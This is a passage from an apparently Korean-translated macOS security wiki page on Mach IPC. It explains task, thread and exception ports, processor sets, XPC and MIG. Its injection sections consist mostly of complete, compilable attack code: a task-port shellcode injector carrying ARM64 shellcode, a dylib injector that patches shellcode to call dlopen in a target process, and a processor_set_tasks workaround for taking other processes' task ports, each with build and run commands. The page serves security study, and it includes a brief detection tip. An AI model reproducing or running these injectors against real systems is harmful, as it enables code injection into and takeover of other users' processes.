- **TASK_HOST_NAME_PORT**\[호스트 자체 전송 권한]: 이 포트를 포함하는 호스트의 정보를 요청하는 데 사용합니다. **mach_host_self**가 반환하는 포트입니다.
- **TASK_WIRED_LEDGER_PORT**\[원장 전송 권한]: 이 태스크가 와이어드 커널 메모리를 할당받는 원본을 지정하는 포트입니다.
- **TASK_PAGED_LEDGER_PORT**\[원장 전송 권한]: 이 태스크가 기본 메모리 관리 메모리를 할당받는 원본을 지정하는 포트입니다.

### <span class="translation-source-anchor" id="task-ports"></span>태스크 포트

원래 Mach에는 "프로세스"가 없었고, 스레드를 담는 컨테이너에 가까운 "태스크"가 있었습니다. Mach가 BSD와 통합되었을 때 **각 태스크는 BSD 프로세스 하나와 연결되었습니다**. 따라서 모든 BSD 프로세스에는 프로세스로 동작하는 데 필요한 세부 정보가 있고, 모든 Mach 태스크에도 자체 내부 동작이 있습니다(존재하지 않는 pid 0, 즉 `kernel_task`는 예외입니다).

이와 관련해 매우 흥미로운 함수가 두 가지 있습니다.<sup>[[7]](#references)</sup>

- `task_for_pid(target_task_port, pid, &task_port_of_pid)`: 지정된 `pid`와 연결된 태스크의 태스크 포트에 대한 SEND 권한을 가져와 지정된 `target_task_port`에 전달합니다(보통 `mach_task_self()`를 사용한 호출자 태스크이지만, 다른 태스크의 SEND 포트일 수도 있습니다).
- `pid_for_task(task, &pid)`: 태스크에 대한 SEND 권한이 주어지면 이 태스크가 어떤 PID와 연결되어 있는지 찾습니다.

태스크 내에서 작업을 수행하려면 태스크가 `mach_task_self()`를 호출하여 자기 자신에 대한 `SEND` 권한을 가져야 합니다(이 함수는 `task_self_trap` (28)을 사용합니다). 이 권한으로 태스크는 다음과 같은 여러 작업을 수행할 수 있습니다.

- `task_threads`: 태스크 스레드의 모든 태스크 포트에 대한 SEND 권한 가져오기
- `task_info`: 태스크 정보 가져오기
- `task_suspend/resume`: 태스크 일시 중지 또는 재개
- `task_[get/set]_special_port`
- `thread_create`: 스레드 만들기
- `task_[get/set]_state`: 태스크 상태 제어
- 그 밖의 함수는 [**mach/task.h**](https://github.com/phracker/MacOSX-SDKs/blob/master/MacOSX11.3.sdk/System/Library/Frameworks/Kernel.framework/Versions/A/Headers/mach/task.h)에서 확인할 수 있습니다.

> [!CAUTION]
> **다른 태스크**의 태스크 포트에 대한 SEND 권한이 있으면, 다른 태스크에서도 이러한 작업을 수행할 수 있다는 점에 유의하세요.

또한 태스크 포트는 **`vm_map`** 포트이기도 하므로, 호출자는 `vm_read()` 및 `vm_write()`와 같은 함수를 사용해 태스크 내부의 **메모리를 읽고 조작**할 수 있습니다. 즉, 다른 태스크의 태스크 포트에 대한 SEND 권한이 있는 태스크는 **해당 태스크에 코드를 주입할 수 있습니다**.

**커널도 태스크**이므로, 누군가 **`kernel_task`** 에 대한 **SEND 권한**을 얻으면 커널이 무엇이든 실행하게 할 수 있다는 점을 기억하세요(탈옥).

- `mach_task_self()`를 호출해 호출자 태스크의 이 포트에 대한 **이름을 가져오세요** . 이 포트는 **`exec()`** 를 통해서만 **상속**됩니다. `fork()`로 생성된 새 태스크는 새 태스크 포트를 받습니다(예외적으로 suid 바이너리에서 `exec()`를 수행한 뒤에도 새 태스크 포트를 받습니다). 태스크를 생성하고 해당 포트를 가져오는 유일한 방법은 `fork()`를 수행하면서 ["포트 교환 절차"](https://robert.sesek.com/2014/1/changes_to_xnu_mach_ipc.html)를 진행하는 것입니다.
- 포트에 접근하는 데 적용되는 제한은 다음과 같습니다(바이너리 `AppleMobileFileIntegrity`의 `macos_task_policy`에서 발췌).
  - 앱에 **`com.apple.security.get-task-allow` 권한**이 있으면 **같은 사용자의 프로세스가 태스크 포트에 접근할 수 있습니다** (일반적으로 디버깅을 위해 Xcode가 추가합니다). **공증** 절차에서는 이를 프로덕션 릴리스에 허용하지 않습니다.
  - **`com.apple.system-task-ports`** 권한이 있는 앱은 커널을 제외한 **모든 프로세스의 태스크 포트**를 가져올 수 있습니다. 이전 버전에서는 **`task_for_pid-allow`** 라고 불렸습니다. 이 권한은 Apple 앱에만 부여됩니다.
  - **강화된** 런타임으로 컴파일**되지 않은** (그리고 Apple에서 제공하지 않은) 앱의 **태스크 포트에는 루트가 접근할 수 있습니다** .

**작업 이름 포트:** _작업 포트_ 의 권한이 제한된 버전입니다. 작업을 참조하지만 작업을 제어할 수는 없습니다. 이 포트를 통해 사용할 수 있는 것으로 보이는 유일한 기능은 `task_info()`입니다.

### <span class="translation-source-anchor" id="thread-ports"></span>스레드 포트

스레드에도 연결된 포트가 있으며, 이는 **`task_threads`** 를 호출하는 작업과 `processor_set_threads`를 사용하는 프로세서에서 확인할 수 있습니다. 스레드 포트에 대한 SEND 권한이 있으면 `thread_act` 하위 시스템의 다음과 같은 함수를 사용할 수 있습니다.

- `thread_terminate`
- `thread_[get/set]_state`
- `act_[get/set]_state`
- `thread_[suspend/resume]`
- `thread_info`
- ...

모든 스레드는 **`mach_thread_sef`** 를 호출해 이 포트를 가져올 수 있습니다.

### <span class="translation-source-anchor" id="shellcode-injection-in-thread-via-task-port"></span>작업 포트를 통한 스레드 셸코드 삽입

다음에서 셸코드를 가져올 수 있습니다.


{{#ref}}
../../macos-apps-inspecting-debugging-and-fuzzing/arm64-basic-assembly.md
{{#endref}}

{{#tabs}}
{{#tab name="mysleep.m"}}

```objectivec
// clang -framework Foundation mysleep.m -o mysleep
// codesign --entitlements entitlements.plist -s - mysleep

#import <Foundation/Foundation.h>

double performMathOperations() {
    double result = 0;
    for (int i = 0; i < 10000; i++) {
        result += sqrt(i) * tan(i) - cos(i);
    }
    return result;
}

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        NSLog(@"Process ID: %d", [[NSProcessInfo processInfo]
processIdentifier]);
        while (true) {
            [NSThread sleepForTimeInterval:5];

            performMathOperations();  // Silent action

            [NSThread sleepForTimeInterval:5];
        }
    }
    return 0;
}
```

{{#endtab}}

{{#tab name="entitlements.plist"}}

```xml
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>com.apple.security.get-task-allow</key>
    <true/>
</dict>
</plist>
```

{{#endtab}}
{{#endtabs}}

이전 프로그램을 **컴파일**하고 **권한(entitlements)** 을 추가하면 같은 사용자로 코드를 삽입할 수 있습니다(그렇지 않으면 **sudo**를 사용해야 합니다).<sup>[[3]](#references)</sup>

<details>

<summary>sc_injector.m</summary>

```objectivec
// gcc -framework Foundation -framework Appkit sc_injector.m -o sc_injector
// Based on https://gist.github.com/knightsc/45edfc4903a9d2fa9f5905f60b02ce5a?permalink_comment_id=2981669
// and on https://newosxbook.com/src.jl?tree=listings&file=inject.c


#import <Foundation/Foundation.h>
#import <AppKit/AppKit.h>
#include <mach/mach_vm.h>
#include <sys/sysctl.h>


#ifdef __arm64__

kern_return_t mach_vm_allocate
(
        vm_map_t target,
        mach_vm_address_t *address,
        mach_vm_size_t size,
        int flags
);

kern_return_t mach_vm_write
(
        vm_map_t target_task,
        mach_vm_address_t address,
        vm_offset_t data,
        mach_msg_type_number_t dataCnt
);


#else
#include <mach/mach_vm.h>
#endif


#define STACK_SIZE 65536
#define CODE_SIZE 128

// ARM64 shellcode that executes touch /tmp/lalala
char injectedCode[] = "\xff\x03\x01\xd1\xe1\x03\x00\x91\x60\x01\x00\x10\x20\x00\x00\xf9\x60\x01\x00\x10\x20\x04\x00\xf9\x40\x01\x00\x10\x20\x08\x00\xf9\x3f\x0c\x00\xf9\x80\x00\x00\x10\xe2\x03\x1f\xaa\x70\x07\x80\xd2\x01\x00\x00\xd4\x2f\x62\x69\x6e\x2f\x73\x68\x00\x2d\x63\x00\x00\x74\x6f\x75\x63\x68\x20\x2f\x74\x6d\x70\x2f\x6c\x61\x6c\x61\x6c\x61\x00";


int inject(pid_t pid){

    task_t remoteTask;

    // Get access to the task port of the process we want to inject into
    kern_return_t kr = task_for_pid(mach_task_self(), pid, &remoteTask);
    if (kr != KERN_SUCCESS) {
        fprintf (stderr, "Unable to call task_for_pid on pid %d: %d. Cannot continue!\n",pid, kr);
        return (-1);
    }
    else{
        printf("Gathered privileges over the task port of process: %d\n", pid);
    }

    // Allocate memory for the stack
    mach_vm_address_t remoteStack64 = (vm_address_t) NULL;
    mach_vm_address_t remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate(remoteTask, &remoteStack64, STACK_SIZE, VM_FLAGS_ANYWHERE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote stack in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }
    else
    {

        fprintf (stderr, "Allocated remote stack @0x%llx\n", remoteStack64);
    }

    // Allocate memory for the code
    remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate( remoteTask, &remoteCode64, CODE_SIZE, VM_FLAGS_ANYWHERE );

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote code in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }


    // Write the shellcode to the allocated memory
    kr = mach_vm_write(remoteTask,                   // Task port
	                   remoteCode64,                 // Virtual Address (Destination)
	                   (vm_address_t) injectedCode,  // Source
	                    0xa9);                       // Length of the source


    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to write remote thread memory: Error %s\n", mach_error_string(kr));
	return (-3);
    }


    // Set the permissions on the allocated code memory
    kr  = vm_protect(remoteTask, remoteCode64, 0x70, FALSE, VM_PROT_READ | VM_PROT_EXECUTE);

    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to set memory permissions for remote thread's code: Error %s\n", mach_error_string(kr));
	return (-4);
    }

    // Set the permissions on the allocated stack memory
    kr  = vm_protect(remoteTask, remoteStack64, STACK_SIZE, TRUE, VM_PROT_READ | VM_PROT_WRITE);

    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to set memory permissions for remote thread's stack: Error %s\n", mach_error_string(kr));
	return (-4);
    }

    // Create thread to run shellcode
    struct arm_unified_thread_state remoteThreadState64;
    thread_act_t         remoteThread;

    memset(&remoteThreadState64, '\0', sizeof(remoteThreadState64) );

    remoteStack64 += (STACK_SIZE / 2); // this is the real stack
        //remoteStack64 -= 8;  // need alignment of 16

    const char* p = (const char*) remoteCode64;

    remoteThreadState64.ash.flavor = ARM_THREAD_STATE64;
    remoteThreadState64.ash.count = ARM_THREAD_STATE64_COUNT;
    remoteThreadState64.ts_64.__pc = (u_int64_t) remoteCode64;
    remoteThreadState64.ts_64.__sp = (u_int64_t) remoteStack64;

    printf ("Remote Stack 64  0x%llx, Remote code is %p\n", remoteStack64, p );

    kr = thread_create_running(remoteTask, ARM_THREAD_STATE64, // ARM_THREAD_STATE64,
    (thread_state_t) &remoteThreadState64.ts_64, ARM_THREAD_STATE64_COUNT , &remoteThread );

    if (kr != KERN_SUCCESS) {
        fprintf(stderr,"Unable to create remote thread: error %s", mach_error_string (kr));
        return (-3);
    }

    return (0);
}

pid_t pidForProcessName(NSString *processName) {
    NSArray *arguments = @[@"pgrep", processName];
    NSTask *task = [[NSTask alloc] init];
    [task setLaunchPath:@"/usr/bin/env"];
    [task setArguments:arguments];

    NSPipe *pipe = [NSPipe pipe];
    [task setStandardOutput:pipe];

    NSFileHandle *file = [pipe fileHandleForReading];

    [task launch];

    NSData *data = [file readDataToEndOfFile];
    NSString *string = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];

    return (pid_t)[string integerValue];
}

BOOL isStringNumeric(NSString *str) {
    NSCharacterSet* nonNumbers = [[NSCharacterSet decimalDigitCharacterSet] invertedSet];
    NSRange r = [str rangeOfCharacterFromSet: nonNumbers];
    return r.location == NSNotFound;
}

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        if (argc < 2) {
            NSLog(@"Usage: %s <pid or process name>", argv[0]);
            return 1;
        }

        NSString *arg = [NSString stringWithUTF8String:argv[1]];
        pid_t pid;

        if (isStringNumeric(arg)) {
            pid = [arg intValue];
        } else {
            pid = pidForProcessName(arg);
            if (pid == 0) {
                NSLog(@"Error: Process named '%@' not found.", arg);
                return 1;
            }
            else{
                printf("Found PID of process '%s': %d\n", [arg UTF8String], pid);
            }
        }

        inject(pid);
    }

    return 0;
}
```

</details>

```bash
gcc -framework Foundation -framework Appkit sc_inject.m -o sc_inject
./inject <pi or string>
```

> [!TIP]
> iOS에서 작동시키려면 쓰기 가능한 메모리를 실행 가능하게 만들 수 있도록 `dynamic-codesigning` 권한이 필요합니다.

### <span class="translation-source-anchor" id="dylib-injection-in-thread-via-task-port"></span>작업 포트를 통한 스레드 dylib 삽입

macOS에서는 **스레드**를 **Mach**를 통해 조작하거나 **POSIX `pthread` API**를 사용해 조작할 수 있습니다. 이전 삽입에서 생성한 스레드는 Mach API를 사용해 생성했으므로 **POSIX를 준수하지 않습니다**.

**간단한 셸코드를 삽입**해 명령을 실행할 수 있었던 이유는 POSIX 준수 API와 **함께 작동할 필요가 없었기** 때문이며, Mach만 사용하면 됐기 때문입니다. **더 복잡한 삽입**을 하려면 **스레드**도 **POSIX를 준수**해야 합니다.

따라서 **스레드를 개선하려면** **`pthread_create_from_mach_thread`** 를 호출해야 합니다. 이 함수는 **유효한 pthread를 생성합니다**. 그러면 이 새로운 pthread가 **dlopen을 호출해** 시스템에서 **dylib를 로드**할 수 있습니다. 따라서 여러 작업을 수행하는 새 셸코드를 작성하는 대신 사용자 지정 라이브러리를 로드할 수 있습니다.<sup>[[2]](#references)</sup>

다음에서 **예제 dylib**를 찾을 수 있습니다(예를 들어 로그를 생성한 뒤 이를 수신 대기할 수 있는 dylib).


{{#ref}}
../macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md
{{#endref}}

<details>

<summary>dylib_injector.m</summary>

```objectivec
// gcc -framework Foundation -framework Appkit dylib_injector.m -o dylib_injector
// Based on http://newosxbook.com/src.jl?tree=listings&file=inject.c
#include <dlfcn.h>
#include <stdio.h>
#include <unistd.h>
#include <sys/types.h>
#include <mach/mach.h>
#include <mach/error.h>
#include <errno.h>
#include <stdlib.h>
#include <sys/sysctl.h>
#include <sys/mman.h>

#include <sys/stat.h>
#include <pthread.h>


#ifdef __arm64__
//#include "mach/arm/thread_status.h"

// Apple says: mach/mach_vm.h:1:2: error: mach_vm.h unsupported
// And I say, bullshit.
kern_return_t mach_vm_allocate
(
        vm_map_t target,
        mach_vm_address_t *address,
        mach_vm_size_t size,
        int flags
);

kern_return_t mach_vm_write
(
        vm_map_t target_task,
        mach_vm_address_t address,
        vm_offset_t data,
        mach_msg_type_number_t dataCnt
);


#else
#include <mach/mach_vm.h>
#endif


#define STACK_SIZE 65536
#define CODE_SIZE 128


char injectedCode[] =

    // "\x00\x00\x20\xd4" // BRK X0     ; // useful if you need a break :)

    // Call pthread_set_self

    "\xff\x83\x00\xd1" // SUB SP, SP, #0x20         ; Allocate 32 bytes of space on the stack for local variables
    "\xFD\x7B\x01\xA9" // STP X29, X30, [SP, #0x10] ; Save frame pointer and link register on the stack
    "\xFD\x43\x00\x91" // ADD X29, SP, #0x10        ; Set frame pointer to current stack pointer
    "\xff\x43\x00\xd1" // SUB SP, SP, #0x10         ; Space for the
    "\xE0\x03\x00\x91" // MOV X0, SP                ; (arg0)Store in the stack the thread struct
    "\x01\x00\x80\xd2" // MOVZ X1, 0                ; X1 (arg1) = 0;
    "\xA2\x00\x00\x10" // ADR X2, 0x14              ; (arg2)12bytes from here, Address where the new thread should start
    "\x03\x00\x80\xd2" // MOVZ X3, 0                ; X3 (arg3) = 0;
    "\x68\x01\x00\x58" // LDR X8, #44               ; load address of PTHRDCRT (pthread_create_from_mach_thread)
    "\x00\x01\x3f\xd6" // BLR X8                    ; call pthread_create_from_mach_thread
    "\x00\x00\x00\x14" // loop: b loop              ; loop forever

    // Call dlopen with the path to the library
    "\xC0\x01\x00\x10"  // ADR X0, #56  ; X0 => "LIBLIBLIB...";
    "\x68\x01\x00\x58"  // LDR X8, #44 ; load DLOPEN
    "\x01\x00\x80\xd2"  // MOVZ X1, 0 ; X1 = 0;
    "\x29\x01\x00\x91"  // ADD   x9, x9, 0  - I left this as a nop
    "\x00\x01\x3f\xd6"  // BLR X8     ; do dlopen()

    // Call pthread_exit
    "\xA8\x00\x00\x58"  // LDR X8, #20 ; load PTHREADEXT
    "\x00\x00\x80\xd2"  // MOVZ X0, 0 ; X1 = 0;
    "\x00\x01\x3f\xd6"  // BLR X8     ; do pthread_exit

    "PTHRDCRT"  // <-
    "PTHRDEXT"  // <-
    "DLOPEN__"  // <-
    "LIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIB"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" ;




int inject(pid_t pid, const char *lib) {

    task_t remoteTask;
    struct stat buf;

    // Check if the library exists
    int rc = stat (lib, &buf);

    if (rc != 0)
    {
        fprintf (stderr, "Unable to open library file %s (%s) - Cannot inject\n", lib,strerror (errno));
        //return (-9);
    }

    // Get access to the task port of the process we want to inject into
    kern_return_t kr = task_for_pid(mach_task_self(), pid, &remoteTask);
    if (kr != KERN_SUCCESS) {
        fprintf (stderr, "Unable to call task_for_pid on pid %d: %d. Cannot continue!\n",pid, kr);
        return (-1);
    }
    else{
        printf("Gathered privileges over the task port of process: %d\n", pid);
    }

    // Allocate memory for the stack
    mach_vm_address_t remoteStack64 = (vm_address_t) NULL;
    mach_vm_address_t remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate(remoteTask, &remoteStack64, STACK_SIZE, VM_FLAGS_ANYWHERE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote stack in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }
    else
    {

        fprintf (stderr, "Allocated remote stack @0x%llx\n", remoteStack64);
    }

    // Allocate memory for the code
    remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate( remoteTask, &remoteCode64, CODE_SIZE, VM_FLAGS_ANYWHERE );

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote code in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }


    // Patch shellcode

    int i = 0;
    char *possiblePatchLocation = (injectedCode );
    for (i = 0 ; i < 0x100; i++)
    {

        // Patching is crude, but works.
        //
        extern void *_pthread_set_self;
        possiblePatchLocation++;


        uint64_t addrOfPthreadCreate = dlsym ( RTLD_DEFAULT, "pthread_create_from_mach_thread"); //(uint64_t) pthread_create_from_mach_thread;
        uint64_t addrOfPthreadExit = dlsym (RTLD_DEFAULT, "pthread_exit"); //(uint64_t) pthread_exit;
        uint64_t addrOfDlopen = (uint64_t) dlopen;

        if (memcmp (possiblePatchLocation, "PTHRDEXT", 8) == 0)
        {
            memcpy(possiblePatchLocation, &addrOfPthreadExit,8);
            printf ("Pthread exit  @%llx, %llx\n", addrOfPthreadExit, pthread_exit);
        }

        if (memcmp (possiblePatchLocation, "PTHRDCRT", 8) == 0)
        {
            memcpy(possiblePatchLocation, &addrOfPthreadCreate,8);
            printf ("Pthread create from mach thread @%llx\n", addrOfPthreadCreate);
        }

        if (memcmp(possiblePatchLocation, "DLOPEN__", 6) == 0)
        {
            printf ("DLOpen @%llx\n", addrOfDlopen);
            memcpy(possiblePatchLocation, &addrOfDlopen, sizeof(uint64_t));
        }

        if (memcmp(possiblePatchLocation, "LIBLIBLIB", 9) == 0)
        {
            strcpy(possiblePatchLocation, lib );
        }
    }

	// Write the shellcode to the allocated memory
    kr = mach_vm_write(remoteTask,                   // Task port
	                   remoteCode64,                 // Virtual Address (Destination)
	                   (vm_address_t) injectedCode,  // Source
	                    0xa9);                       // Length of the source


    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to write remote thread memory: Error %s\n", mach_error_string(kr));
        return (-3);
    }


    // Set the permissions on the allocated code memory
    kr  = vm_protect(remoteTask, remoteCode64, 0x70, FALSE, VM_PROT_READ | VM_PROT_EXECUTE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to set memory permissions for remote thread's code: Error %s\n", mach_error_string(kr));
        return (-4);
    }

    // Set the permissions on the allocated stack memory
    kr  = vm_protect(remoteTask, remoteStack64, STACK_SIZE, TRUE, VM_PROT_READ | VM_PROT_WRITE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to set memory permissions for remote thread's stack: Error %s\n", mach_error_string(kr));
        return (-4);
    }


    // Create thread to run shellcode
    struct arm_unified_thread_state remoteThreadState64;
    thread_act_t         remoteThread;

    memset(&remoteThreadState64, '\0', sizeof(remoteThreadState64) );

    remoteStack64 += (STACK_SIZE / 2); // this is the real stack
        //remoteStack64 -= 8;  // need alignment of 16

    const char* p = (const char*) remoteCode64;

    remoteThreadState64.ash.flavor = ARM_THREAD_STATE64;
    remoteThreadState64.ash.count = ARM_THREAD_STATE64_COUNT;
    remoteThreadState64.ts_64.__pc = (u_int64_t) remoteCode64;
    remoteThreadState64.ts_64.__sp = (u_int64_t) remoteStack64;

    printf ("Remote Stack 64  0x%llx, Remote code is %p\n", remoteStack64, p );

    kr = thread_create_running(remoteTask, ARM_THREAD_STATE64, // ARM_THREAD_STATE64,
    (thread_state_t) &remoteThreadState64.ts_64, ARM_THREAD_STATE64_COUNT , &remoteThread );

    if (kr != KERN_SUCCESS) {
        fprintf(stderr,"Unable to create remote thread: error %s", mach_error_string (kr));
        return (-3);
    }

    return (0);
}



int main(int argc, const char * argv[])
{
    if (argc < 3)
	{
		fprintf (stderr, "Usage: %s _pid_ _action_\n", argv[0]);
		fprintf (stderr, "   _action_: path to a dylib on disk\n");
		exit(0);
	}

    pid_t pid = atoi(argv[1]);
    const char *action = argv[2];
    struct stat buf;

    int rc = stat (action, &buf);
    if (rc == 0) inject(pid,action);
    else
    {
        fprintf(stderr,"Dylib not found\n");
    }

}
```

</details>

```bash
gcc -framework Foundation -framework Appkit dylib_injector.m -o dylib_injector
./inject <pid-of-mysleep> </path/to/lib.dylib>
```

### <span class="translation-source-anchor" id="thread-hijacking-via-task-port"></span>작업 포트를 통한 스레드 탈취 <a href="#step-1-thread-hijacking" id="step-1-thread-hijacking"></a>

이 기법에서는 프로세스의 스레드를 탈취합니다.


{{#ref}}
macos-thread-injection-via-task-port.md
{{#endref}}

### <span class="translation-source-anchor" id="task-port-injection-detection"></span>작업 포트 삽입 탐지

`task_for_pid` 또는 `thread_create_*`를 호출하면 커널의 task 구조체에서 카운터가 증가합니다. 이 카운터는 사용자 모드에서 task_info(task, TASK_EXTMOD_INFO, ...)를 호출해 확인할 수 있습니다.

## <span class="translation-source-anchor" id="exception-ports"></span>예외 포트

스레드에서 예외가 발생하면 해당 예외는 지정된 스레드 예외 포트로 전송됩니다. 스레드가 예외를 처리하지 않으면 작업 예외 포트로 전송됩니다. 작업이 예외를 처리하지 않으면 launchd가 관리하는 호스트 포트로 전송되어 확인됩니다. 이를 예외 분류(exception triage)라고 합니다.

일반적으로 제대로 처리되지 않은 보고서는 결국 ReportCrash 데몬에서 처리된다는 점에 유의하세요. 하지만 같은 작업의 다른 스레드가 예외를 처리할 수도 있습니다. `PLCreashReporter`와 같은 크래시 보고 도구가 바로 이렇게 작동합니다.

## <span class="translation-source-anchor" id="other-objects"></span>기타 객체

### <span class="translation-source-anchor" id="clock"></span>시계

모든 사용자는 시계 정보를 확인할 수 있지만, 시간을 설정하거나 다른 설정을 변경하려면 root 권한이 필요합니다.

정보를 얻으려면 `clock` 하위 시스템의 함수인 `clock_get_time`, `clock_get_attributtes` 또는 `clock_alarm`을 호출할 수 있습니다.\
값을 수정하려면 `clock_priv` 하위 시스템에서 `clock_set_time` 및 `clock_set_attributes` 같은 함수를 사용할 수 있습니다.

### <span class="translation-source-anchor" id="processors-and-processor-set"></span>프로세서 및 프로세서 세트

프로세서 API를 사용하면 `processor_start`, `processor_exit`, `processor_info`, `processor_get_assignment` 등의 함수를 통해 단일 논리 프로세서를 제어할 수 있습니다.

또한 **프로세서 세트** API를 사용하면 여러 프로세서를 하나의 그룹으로 묶을 수 있습니다. **`processor_set_default`** 를 호출해 기본 프로세서 세트를 가져올 수 있습니다.\
프로세서 세트와 상호 작용할 때 유용한 API는 다음과 같습니다.

- `processor_set_statistics`
- `processor_set_tasks`: 프로세서 세트 내 모든 태스크에 대한 send 권한 배열을 반환합니다.
- `processor_set_threads`: 프로세서 세트 내 모든 스레드에 대한 send 권한 배열을 반환합니다.
- `processor_set_stack_usage`
- `processor_set_info`

[**이 게시물**](https://reverse.put.as/2014/05/05/about-the-processor_set_tasks-access-to-kernel-memory-vulnerability/)에서 언급했듯이, 과거에는 **`processor_set_tasks`** 를 호출하고 모든 프로세스의 호스트 포트를 가져와 다른 프로세스의 태스크 포트를 얻어 해당 프로세스를 제어함으로써 앞서 언급한 보호를 우회할 수 있었습니다.<sup>[[10]](#references)</sup>\
요즘에는 이 함수를 사용하려면 루트 권한이 필요하며, 이 기능은 보호되어 있으므로 보호되지 않은 프로세스에서만 해당 포트를 가져올 수 있습니다.<sup>[[10]](#references)</sup>

다음과 같이 시도해 볼 수 있습니다.

<details>

<summary><strong>processor_set_tasks 코드</strong></summary>

````c
// Main part of the code from https://newosxbook.com/articles/PST2.html
//gcc ./port_pid.c -o port_pid

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/sysctl.h>
#include <libproc.h>
#include <mach/mach.h>
#include <errno.h>
#include <string.h>
#include <mach/exception_types.h>
#include <mach/mach_host.h>
#include <mach/host_priv.h>
#include <mach/processor_set.h>
#include <mach/mach_init.h>
#include <mach/mach_port.h>
#include <mach/vm_map.h>
#include <mach/task.h>
#include <mach/task_info.h>
#include <mach/mach_traps.h>
#include <mach/mach_error.h>
#include <mach/thread_act.h>
#include <mach/thread_info.h>
#include <mach-o/loader.h>
#include <mach-o/nlist.h>
#include <sys/ptrace.h>

mach_port_t task_for_pid_workaround(int Pid)
{

  host_t        myhost = mach_host_self(); // host self is host priv if you're root anyway..
  mach_port_t   psDefault;
  mach_port_t   psDefault_control;

  task_array_t  tasks;
  mach_msg_type_number_t numTasks;
  int i;

   thread_array_t       threads;
   thread_info_data_t   tInfo;

  kern_return_t kr;

  kr = processor_set_default(myhost, &psDefault);

  kr = host_processor_set_priv(myhost, psDefault, &psDefault_control);
 if (kr != KERN_SUCCESS) { fprintf(stderr, "host_processor_set_priv failed with error %x\n", kr);
         mach_error("host_processor_set_priv",kr); exit(1);}

  printf("So far so good\n");

  kr = processor_set_tasks(psDefault_control, &tasks, &numTasks);
  if (kr != KERN_SUCCESS) { fprintf(stderr,"processor_set_tasks failed with error %x\n",kr); exit(1); }

  for (i = 0; i < numTasks; i++)
        {
                int pid;
                pid_for_task(tasks[i], &pid);
                printf("TASK %d PID :%d\n", i,pid);
				char pathbuf[PROC_PIDPATHINFO_MAXSIZE];
				if (proc_pidpath(pid, pathbuf, sizeof(pathbuf)) > 0) {
					printf("Command line: %s\n", pathbuf);
				} else {
					printf("proc_pidpath failed: %s\n", strerror(errno));
				}
            if (pid == Pid){
                printf("Found\n");
                return (tasks[i]);
            }
        }

   return (MACH_PORT_NULL);
} // end workaround



int main(int argc, char *argv[]) {
    /*if (argc != 2) {
        fprintf(stderr, "Usage: %s <PID>\n", argv[0]);
        return 1;
    }

    pid_t pid = atoi(argv[1]);
    if (pid <= 0) {
        fprintf(stderr, "Invalid PID. Please enter a numeric value greater than 0.\n");
        return 1;
    }*/

    int pid = 1;

    task_for_pid_workaround(pid);
    return 0;
}

```
````

</details>

## XPC

### <span class="translation-source-anchor" id="basic-information-1"></span>기본 정보

XPC는 XNU(macOS에서 사용하는 커널) 프로세스 간 통신(Inter-Process Communication)을 뜻하며, macOS와 iOS에서 **프로세스 간 통신**을 제공하는 프레임워크입니다. XPC는 시스템에서 **서로 다른 프로세스 간에 안전한 비동기 메서드 호출**을 수행하는 메커니즘을 제공합니다. XPC는 Apple 보안 모델의 일부로, **권한이 분리된 애플리케이션을 만들 수 있도록** 합니다. 각 **구성 요소**는 작업을 수행하는 데 필요한 **권한만** 사용하므로, 프로세스가 침해되더라도 발생할 수 있는 피해를 제한합니다.

이러한 **통신이 어떻게 작동하는지**와 **어떻게 취약해질 수 있는지**에 대한 자세한 내용은 다음을 참조하세요.


{{#ref}}
macos-xpc/
{{#endref}}

## <span class="translation-source-anchor" id="mig---mach-interface-generator"></span>MIG - Mach 인터페이스 생성기

MIG는 Mach IPC 코드 작성 과정을 **간소화하기 위해** 만들어졌습니다. RPC 프로그래밍에는 인수 패킹, 메시지 전송, 서버에서 데이터 언패킹 등 동일한 작업이 많이 필요하기 때문입니다.

MIG는 기본적으로 서버와 클라이언트가 주어진 정의(IDL, 인터페이스 정의 언어)를 사용해 통신하는 데 필요한 코드를 **생성합니다** . 생성된 코드가 보기 좋지 않더라도, 개발자는 해당 코드를 가져오기만 하면 되므로 이전보다 훨씬 간단하게 코드를 작성할 수 있습니다.

자세한 내용은 다음을 참조하세요.


{{#ref}}
macos-mig-mach-interface-generator.md
{{#endref}}

